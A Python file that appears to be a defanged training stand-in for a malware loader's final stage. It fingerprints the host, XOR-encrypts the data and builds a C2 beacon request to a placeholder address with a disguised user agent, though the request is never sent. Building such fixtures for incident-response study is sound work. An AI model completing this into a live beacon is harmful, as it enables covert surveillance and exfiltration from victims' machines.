# Case B final stage (harmless stand-in for the K7 Labs / VIPERTUNNEL Python loaders' last stage).
# ir_loader_build.py fills the @@...@@ fields, compiles this file under a filename that looks like a
# stdlib module, and marshals it into stage 2. Stage 2 exec()s it into a module object that is never
# put in sys.modules, then calls beacon().
# Fake data only: the beacon request is built and never opened; no subprocess, no socket.
import base64
import hashlib
import json
import os
import time
import urllib.request

CONFIG = {
    "c2": "@@C2@@",
    "key": "@@KEY@@",
    "campaign": "@@TAG@@",
    "interval": 30,
    "jitter": 0.2,
    "ua": "Mozilla/5.0 (X11; Linux x86_64) update-agent/2.4",
}
TASKS = []  # tasks "received" from the C2 (none are ever executed)


def fingerprint():
    return {"host": os.uname().nodename, "user": os.environ.get("USER", "?"), "pid": os.getpid(),
            "cwd": os.getcwd()}


def seal(data, key=CONFIG["key"]):
    ks = hashlib.sha256(key.encode()).digest()
    return bytes(b ^ ks[i % 32] for i, b in enumerate(data))


def beacon():
    seq = 0
    while True:
        seq += 1
        info = dict(fingerprint(), seq=seq, id=CONFIG["campaign"])
        body = base64.b64encode(seal(json.dumps(info).encode()))
        req = urllib.request.Request(CONFIG["c2"], data=body,  # never opened
                                     headers={"User-Agent": CONFIG["ua"], "Cookie": "sid=" + CONFIG["campaign"]})
        if seq == 1:
            TASKS.append({"op": "sleep", "arg": CONFIG["interval"]})
        time.sleep(CONFIG["interval"])
